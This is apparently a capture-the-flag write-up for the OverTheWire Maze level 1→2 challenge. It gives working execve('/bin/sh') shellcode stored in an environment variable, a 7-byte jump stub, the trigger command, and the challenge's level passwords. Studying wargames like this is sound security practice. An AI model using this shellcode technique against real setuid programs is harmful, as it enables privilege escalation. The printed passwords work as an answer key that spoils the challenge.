---
title: "OverTheWire Maze — Level 1 → 2"
description: "A step by step tutorial for OverTheWire Maze Level 1 → 2."
pubDate: "2025-03-07"
slug: "overTheWire-Maze-Level-1-to-2"
category: "Reverse Engineering"
series: "maze"
seriesOrder: 2
difficulty: "Advanced"
tags: ["overthewire", "reverse-engineering", "pwn", "shellcode", "gdb", "suid", "ssh"]
officialUrl: "https://overthewire.org/wargames/maze/maze2.html"
comments: true
readingTime: 4
---

## Login

Use the password from Level 1:

```bash
ssh maze1@maze.labs.overthewire.org -p 2225
# password: fooghihahr
```

Binary to exploit:

```bash
/maze/maze1
```

---

## Task

`/maze/maze1` has an **8-byte buffer** and copies our argv into it, then **executes the buffer** as code:

```c
char buf[8];
strncpy(buf, argv[1], 8);
/* … later … */
((void(*)(void))buf)();   // execute whatever we put in buf
```

Eight bytes isn’t enough for a full `/bin/sh` shellcode. So we’ll put the **real shellcode in an environment variable**, and make a **7-byte stub** in the argv buffer that **jumps** into that environment variable.

---

## A little bit of Theory

When a program restricts an input buffer to only **8 bytes** (`strncpy(buf, argv[1], 8)`), you cannot fit a full syscall sequence directly inside `buf`. Instead, this exercise illustrates **two-stage control transfer** across process memory regions:

```text
  Stage 1: buf[8] on stack           Stage 2: envp string near top of stack
  ┌──────────────────────────┐       ┌────────────────────┬──────────────────┐
  │ b8 0c df ff ff  (5 B)    │       │ 0x90 × 100 padding │ main routine     │
  │ ff e0           (2 B)    │──────▶│ (landing cushion)  │ in env var SC    │
  └──────────────────────────┘       └────────────────────┴──────────────────┘
   7 bytes total (<= 8 bytes!)
```

* **Why 7 bytes fit with 1 byte to spare:** In 32-bit x86 machine code, `mov eax, imm32` encodes as `b8` followed by a 4-byte little-endian immediate (`5 bytes`), and `jmp eax` encodes as `ff e0` (`2 bytes`), totaling exactly **7 bytes**.
* **Where environment strings live in Linux process memory:** On `execve()`, the Linux kernel copies `argv` and `envp` strings near the top of the user-space stack (right below the `auxv` vector). Because `envp` holds arbitrary user-defined key/value strings up to several kilobytes, it provides ample contiguous space when a stack buffer is tiny.
* **Why `objdump` / `ndisasm` helps verify alignment:** Checking `ndisasm -b32` on the 7-byte stub confirms there are zero embedded `0x00` bytes (which would cause `strncpy` to pad early or `argv` to truncate).
* **Defensive takeaway (`W^X` and ASLR):** Casting a writable data array to a function pointer `((void(*)(void))buf)()` violates strict Write-XOR-Execute (`W^X`). On modern Linux builds compiled with `-z noexecstack` and kernel ASLR enabled, both the stack buffer and environment pages are marked non-executable (`RW` without `X`), and environment addresses shift randomly on every launch—blocking both stages completely.

---

## Solution

### 1) Load real shellcode into an env var

```bash
export SC=$(python -c 'print("\x90"*100 + "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x89\xc1\x89\xc2\xb0\x0b\xcd\x80\x31\xc0\x40\xcd\x80")')
```

* `\x90*100` = NOP sled.
* Payload = classic 32-bit `execve("/bin/sh")` followed by clean exit.

> Note: On OTW, the `SC` address was at `0xffffdf0c` during testing.
> If it differs on your run, use `gdb` on a tiny helper to print `getenv("SC")`.

### 2) Build a 7-byte jump stub

We assemble a tiny program that just jumps to `0xffffdf0c`:

```asm
; pwn.asm
section .text
global _start
_start:
    mov eax, 0xffffdf0c
    jmp eax
```

Assemble & link (32-bit):

```bash
nasm -f elf pwn.asm
ld -m elf_i386 -s -o pwn pwn.o
```

Extract the machine code (or use the bytes below directly):

```
\xb8\x0c\xdf\xff\xff\xff\xe0
```

(That’s `mov eax,0xffffdf0c` → `b8 0c df ff ff` and `jmp eax` → `ff e0`.)

### 3) Trigger the exploit

```bash
/maze/maze1 $(python -c 'print("\xb8\x0c\xdf\xff\xff\xff\xe0")')
```

If the address is right, you get a shell as **maze1**; read the next password:

```bash
cat /etc/maze_pass/maze2
# beinguthok   (at the time of writing)
```

---

## Troubleshooting quick tips

* **No shell / program just exits** → ENV address mismatch. Use `gdb` and:

  ```gdb
  (gdb) p (char*)getenv("SC")
  $1 = 0xffffdf0c
  ```

  Re-encode the stub with the printed address (little-endian).
* **`-m32` not found** → try without it; on OTW hosts 32-bit is available.
* **ENV stripped?** → setuid doesn’t strip arbitrary names; avoid `LD_*` vars.

---

**Congrats 🎉** You just chained a **jump stub** with **ENV shellcode** to pop a shell and grab the **maze2** password. Onward to the next level!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)

